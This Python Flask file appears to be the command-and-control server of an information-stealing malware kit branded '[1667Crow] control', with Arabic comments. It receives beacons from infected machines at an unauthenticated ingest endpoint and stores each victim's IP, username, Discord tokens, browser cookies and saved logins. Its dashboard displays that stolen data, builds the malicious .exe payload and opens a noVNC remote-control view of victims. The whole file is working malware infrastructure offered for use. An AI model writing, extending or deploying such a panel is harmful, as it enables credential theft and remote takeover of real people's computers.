# server.py — Render-compatible
import os, json, time, secrets, base64, hashlib, sqlite3
from pathlib import Path
from flask import Flask, request, render_template_string, redirect, session, jsonify, send_file

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", secrets.token_hex(32))

# Render persistent disk → /var/data (لو مافيه disk، استخدم /tmp)
DATA_DIR = Path(os.environ.get("DATA_DIR", "/var/data" if os.path.isdir("/var/data") else "data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
DB = str(DATA_DIR / "panel.db")
BUILDS_DIR = DATA_DIR / "builds"; BUILDS_DIR.mkdir(exist_ok=True)
PASSWORD = os.environ.get("PANEL_PASSWORD", "bb123")

def db():
    c = sqlite3.connect(DB, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def init_db():
    c = db()
    c.execute("""CREATE TABLE IF NOT EXISTS victims (
        hwid TEXT PRIMARY KEY, ip TEXT, os TEXT, user TEXT,
        last_seen REAL, token TEXT, cookies TEXT, logins TEXT
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS builds (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        created REAL, filename TEXT, downloads INTEGER DEFAULT 0
    )""")
    c.execute("""CREATE TABLE IF NOT EXISTS logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        t REAL, hwid TEXT, user TEXT, ip TEXT, os TEXT, event TEXT
    )""")
    c.commit(); c.close()

init_db()

def auth_ok():
    return session.get("auth") or request.headers.get("X-API-KEY") == PASSWORD

# ---------- auth ----------
@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        if request.form.get("pw") == PASSWORD:
            session["auth"] = True
            return redirect("/dashboard")
        return render_template_string(LOGIN_HTML, err="wrong password")
    return render_template_string(LOGIN_HTML, err="")

@app.route("/dashboard")
def dashboard():
    if not session.get("auth"): return redirect("/")
    return render_template_string(DASH_HTML)

@app.route("/healthz")
def healthz():
    return "ok", 200

# ---------- API ----------
@app.route("/api/victims")
def api_victims():
    if not auth_ok(): return jsonify({"error": "auth"}), 401
    c = db()
    rows = [dict(r) for r in c.execute("SELECT * FROM victims ORDER BY last_seen DESC").fetchall()]
    c.close()
    for r in rows:
        r["online"] = (time.time() - (r["last_seen"] or 0)) < 120
    return jsonify(rows)

@app.route("/api/delete/<hwid>", methods=["DELETE"])
def api_delete(hwid):
    if not auth_ok(): return jsonify({"error": "auth"}), 401
    c = db(); c.execute("DELETE FROM victims WHERE hwid=?", (hwid,)); c.commit(); c.close()
    return jsonify({"ok": True})

@app.route("/api/build", methods=["POST"])
def api_build():
    if not auth_ok(): return jsonify({"error": "auth"}), 401
    # على Render ما نبني — نرجع رابط GitHub Actions أو builder خارجي
    builder_url = os.environ.get("BUILDER_URL", "").strip()
    if builder_url:
        import urllib.request
        try:
            req = urllib.request.Request(builder_url + "/api/build", method="POST",
                headers={"X-API-KEY": PASSWORD, "Content-Type": "application/json"},
                data=json.dumps({"panel_url": os.environ.get("PANEL_URL", "")}).encode())
            with urllib.request.urlopen(req, timeout=90) as r:
                return jsonify(json.loads(r.read().decode()))
        except Exception as e:
            return jsonify({"ok": False, "error": f"builder unreachable: {e}"}), 502
    # fallback: pyinstaller محلي (لو الـ plan يسمح)
    try:
        from builder import build
        fn = build(api_url=os.environ.get("PANEL_URL", "http://127.0.0.1:5000") + "/api/ingest")
        c = db()
        c.execute("INSERT INTO builds(created,filename) VALUES(?,?)", (time.time(), fn))
        c.commit(); c.close()
        return jsonify({"ok": True, "file": fn, "url": f"/download/{fn}"})
    except Exception as e:
        return jsonify({"ok": False, "error": f"build failed on render (use BUILDER_URL): {e}"}), 500

@app.route("/download/<fn>")
def download(fn):
    if not session.get("auth"): return redirect("/")
    p = BUILDS_DIR / fn
    if not p.is_file(): return "not found", 404
    c = db(); c.execute("UPDATE builds SET downloads=downloads+1 WHERE filename=?", (fn,)); c.commit(); c.close()
    return send_file(p, as_attachment=True)

@app.route("/api/ingest", methods=["POST"])
def api_ingest():
    d = request.get_json(force=True, silent=True) or {}
    hwid = d.get("hwid") or hashlib.sha256((request.remote_addr or "").encode()).hexdigest()[:16]
    c = db()
    old = c.execute("SELECT * FROM victims WHERE hwid=?", (hwid,)).fetchone()
    rec = dict(old) if old else {}
    rec.update({
        "hwid": hwid,
        "ip": d.get("ip") or request.headers.get("X-Forwarded-For", request.remote_addr),
        "os": d.get("os", rec.get("os")),
        "user": d.get("user", rec.get("user")),
        "last_seen": time.time(),
        "token": json.dumps(d.get("token", json.loads(rec.get("token", "[]")))),
        "cookies": json.dumps(d.get("cookies", json.loads(rec.get("cookies", "[]")))),
        "logins": json.dumps(d.get("logins", json.loads(rec.get("logins", "[]")))),
    })
    c.execute("""INSERT INTO victims(hwid,ip,os,user,last_seen,token,cookies,logins)
                 VALUES(?,?,?,?,?,?,?,?)
                 ON CONFLICT(hwid) DO UPDATE SET
                 ip=excluded.ip, os=excluded.os, user=excluded.user,
                 last_seen=excluded.last_seen, token=excluded.token,
                 cookies=excluded.cookies, logins=excluded.logins""",
              (rec["hwid"], rec["ip"], rec["os"], rec["user"], rec["last_seen"],
               rec["token"], rec["cookies"], rec["logins"]))
    c.execute("INSERT INTO logs(t,hwid,user,ip,os,event) VALUES(?,?,?,?,?,?)",
              (time.time(), hwid, rec.get("user"), rec.get("ip"), rec.get("os"), "beacon"))
    c.commit(); c.close()
    return jsonify({"ok": True})

@app.route("/api/log")
def api_log():
    if not auth_ok(): return jsonify({"error": "auth"}), 401
    c = db()
    rows = [dict(r) for r in c.execute("SELECT * FROM logs ORDER BY id DESC LIMIT 200").fetchall()]
    c.close()
    return jsonify(rows)

@app.route("/remote/<hwid>")
def remote(hwid):
    if not session.get("auth"): return redirect("/")
    return render_template_string(REMOTE_HTML, hwid=hwid)

# ---------- HTML ----------
LOGIN_HTML = """<!doctype html><html><head><title>Login</title>
<style>body{background:#0d0d10;color:#e6e6e6;font-family:monospace;display:flex;align-items:center;justify-content:center;height:100vh;margin:0}
.box{background:#1a1a22;padding:40px;border-radius:10px;border:1px solid #2a2a35;width:300px}
h1{font-size:18px;color:#8a8aff;margin:0 0 20px}
input{width:100%;padding:10px;background:#0d0d10;border:1px solid #2a2a35;color:#e6e6e6;border-radius:6px;font-family:monospace;box-sizing:border-box}
button{margin-top:12px;width:100%;padding:10px;background:#8a8aff;border:0;color:#000;border-radius:6px;cursor:pointer;font-weight:bold}
.err{color:#ff5a5a;font-size:12px;margin-top:8px;min-height:16px}</style></head>
<body><div class="box"><h1>[1667Crow] control</h1>
<form method="post"><input name="pw" type="password" placeholder="password" autofocus>
<button>login</button></form>
<div class="err">{{err}}</div></div></body></html>"""

DASH_HTML = """<!doctype html><html><head><title>Panel</title>
<style>
body{background:#0d0d10;color:#e6e6e6;font-family:monospace;margin:0}
nav{background:#1a1a22;padding:14px 20px;border-bottom:1px solid #2a2a35;display:flex;gap:20px;align-items:center}
nav a{color:#8a8aff;text-decoration:none;cursor:pointer;padding:4px 8px;border-radius:4px}
nav a.active{background:#2a2a35}
nav .status{margin-left:auto;font-size:12px}
.on{color:#4ade80}.off{color:#ff5a5a}
main{padding:20px;max-width:1200px;margin:0 auto}
.card{background:#1a1a22;border:1px solid #2a2a35;border-radius:8px;padding:16px;margin-bottom:12px}
.vid{display:flex;gap:12px;align-items:center}
.vid .name{font-weight:bold}
.vid .meta{color:#888;font-size:12px}
.vid .actions{margin-left:auto;display:flex;gap:8px}
button.act{background:#2a2a35;color:#e6e6e6;border:0;padding:6px 12px;border-radius:4px;cursor:pointer;font-family:monospace}
button.act.danger{background:#3a1a1a;color:#ff5a5a}
button.act:hover{background:#3a3a4a}
button.act.danger:hover{background:#4a1a1a}
pre{background:#0d0d10;padding:10px;border-radius:4px;overflow:auto;font-size:12px;max-height:300px}
.modal{position:fixed;inset:0;background:rgba(0,0,0,.7);display:none;align-items:center;justify-content:center}
.modal.show{display:flex}
.modal .inner{background:#1a1a22;padding:20px;border-radius:8px;max-width:700px;width:90%;max-height:80vh;overflow:auto;border:1px solid #2a2a35}
.section{margin-bottom:16px}
.section h3{color:#8a8aff;font-size:13px;margin:0 0 8px}
.dl-box{margin-top:14px;padding:14px;background:#0d0d10;border:1px solid #2a2a35;border-radius:8px;display:none}
.dl-box.show{display:block}
.dl-box a{display:inline-block;margin-top:8px;padding:10px 18px;background:#4ade80;color:#000;text-decoration:none;border-radius:6px;font-weight:bold}
.dl-box .fname{color:#8a8aff;font-size:13px}
</style></head><body>
<nav>
<a data-tab="victims" class="active">Victim</a>
<a data-tab="build">Build</a>
<a data-tab="log">Log</a>
<div class="status"><span id="status" class="off">offline</span></div>
</nav>
<main>
<div id="tab-victims"></div>
<div id="tab-build" style="display:none">
<div class="card"><h3>Generate build</h3>
<button class="act" id="buildBtn">Build .exe</button>
<div class="dl-box" id="dlBox">
  <div class="fname" id="dlName"></div>
  <a id="dlLink" href="#">⬇ download</a>
</div>
</div></div>
<div id="tab-log" style="display:none"><div class="card"><pre id="logBox">no logs</pre></div></div>
</main>
<div class="modal" id="modal"><div class="inner" id="modalInner"></div></div>
<script>
async function api(p, o={}) { const r = await fetch(p, o); return r.json(); }
function esc(s){return String(s).replace(/[&<>]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]))}
let lastVictims = [];
async function loadVictims() {
  const v = await api('/api/victims');
  lastVictims = v;
  const anyOnline = v.some(x => x.online);
  document.getElementById('status').textContent = anyOnline ? 'online' : 'offline';
  document.getElementById('status').className = anyOnline ? 'on' : 'off';
  const el = document.getElementById('tab-victims');
  if (!v.length) { el.innerHTML = '<div class="card" style="color:#888">no victims</div>'; return; }
  el.innerHTML = v.map(x => `
    <div class="card vid">
      <div>
        <div class="name">${esc(x.user||'unknown')} <span style="color:#888;font-size:12px">${esc(x.hwid||'')}</span>
        ${x.online ? '<span style="color:#4ade80;font-size:11px">● online</span>' : '<span style="color:#ff5a5a;font-size:11px">● offline</span>'}</div>
        <div class="meta">${esc(x.os||'')} • ${esc(x.ip||'')} • ${new Date((x.last_seen||0)*1000).toLocaleString()}</div>
      </div>
      <div class="actions">
        <button class="act" onclick="detail('${esc(x.hwid)}')">details</button>
        <button class="act" onclick="window.open('/remote/${esc(x.hwid)}','_blank')">remote</button>
        <button class="act danger" onclick="del('${esc(x.hwid)}')">delete</button>
      </div>
    </div>`).join('');
}
async function detail(hwid) {
  const x = lastVictims.find(y => y.hwid === hwid); if (!x) return;
  let tk=[],ck=[],lg=[];
  try{tk=JSON.parse(x.token||'[]')}catch(e){}
  try{ck=JSON.parse(x.cookies||'[]')}catch(e){}
  try{lg=JSON.parse(x.logins||'[]')}catch(e){}
  document.getElementById('modalInner').innerHTML = `
    <div class="section"><h3>discord tokens (${tk.length})</h3><pre>${esc(JSON.stringify(tk,null,2))}</pre></div>
    <div class="section"><h3>cookies (${ck.length})</h3><pre>${esc(JSON.stringify(ck,null,2))}</pre></div>
    <div class="section"><h3>logins (${lg.length})</h3><pre>${esc(JSON.stringify(lg,null,2))}</pre></div>
    <button class="act" onclick="document.getElementById('modal').classList.remove('show')">close</button>`;
  document.getElementById('modal').classList.add('show');
}
async function del(hwid) {
  if (!confirm('delete '+hwid+'?')) return;
  await api('/api/delete/'+hwid, {method:'DELETE'});
  loadVictims();
}
async function build() {
  const btn = document.getElementById('buildBtn');
  const box = document.getElementById('dlBox');
  btn.disabled = true; btn.textContent = 'building...';
  box.classList.remove('show');
  try {
    const r = await api('/api/build', {method:'POST'});
    if (r.ok) {
      document.getElementById('dlName').textContent = '✓ ' + r.file;
      const link = document.getElementById('dlLink');
      link.href = r.url;
      link.download = r.file;
      box.classList.add('show');
      btn.textContent = 'Build again';
    } else {
      alert('build failed: ' + (r.error||'unknown'));
      btn.textContent = 'Build .exe';
    }
  } catch(e) {
    alert('build failed');
    btn.textContent = 'Build .exe';
  }
  btn.disabled = false;
}
document.getElementById('buildBtn').onclick = build;
document.querySelectorAll('nav a[data-tab]').forEach(a => a.onclick = () => {
  document.querySelectorAll('nav a[data-tab]').forEach(x=>x.classList.remove('active'));
  a.classList.add('active');
  ['victims','build','log'].forEach(t => document.getElementById('tab-'+t).style.display = (t===a.dataset.tab)?'block':'none');
  if (a.dataset.tab === 'log') loadLog();
});
async function loadLog() {
  const r = await api('/api/log');
  document.getElementById('logBox').textContent = JSON.stringify(r, null, 2);
}
loadVictims();
setInterval(loadVictims, 5000);
</script></body></html>"""

REMOTE_HTML = """<!doctype html><html><head><title>Remote - {{hwid}}</title>
<style>body{background:#0d0d10;color:#e6e6e6;font-family:monospace;margin:0}
header{background:#1a1a22;padding:14px 20px;border-bottom:1px solid #2a2a35}
header a{color:#8a8aff;text-decoration:none}
main{padding:20px}
iframe{width:100%;height:75vh;border:1px solid #2a2a35;border-radius:8px;background:#000}
.note{color:#888;font-size:12px;margin-bottom:10px}
</style></head><body>
<header><a href="/dashboard">← back</a> &nbsp; remote: {{hwid}}</header>
<main>
<div class="note">noVNC / websockify endpoint</div>
<iframe src="http://127.0.0.1:6080/vnc.html?autoconnect=1&host=127.0.0.1&port=5900"></iframe>
</main></body></html>"""

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)
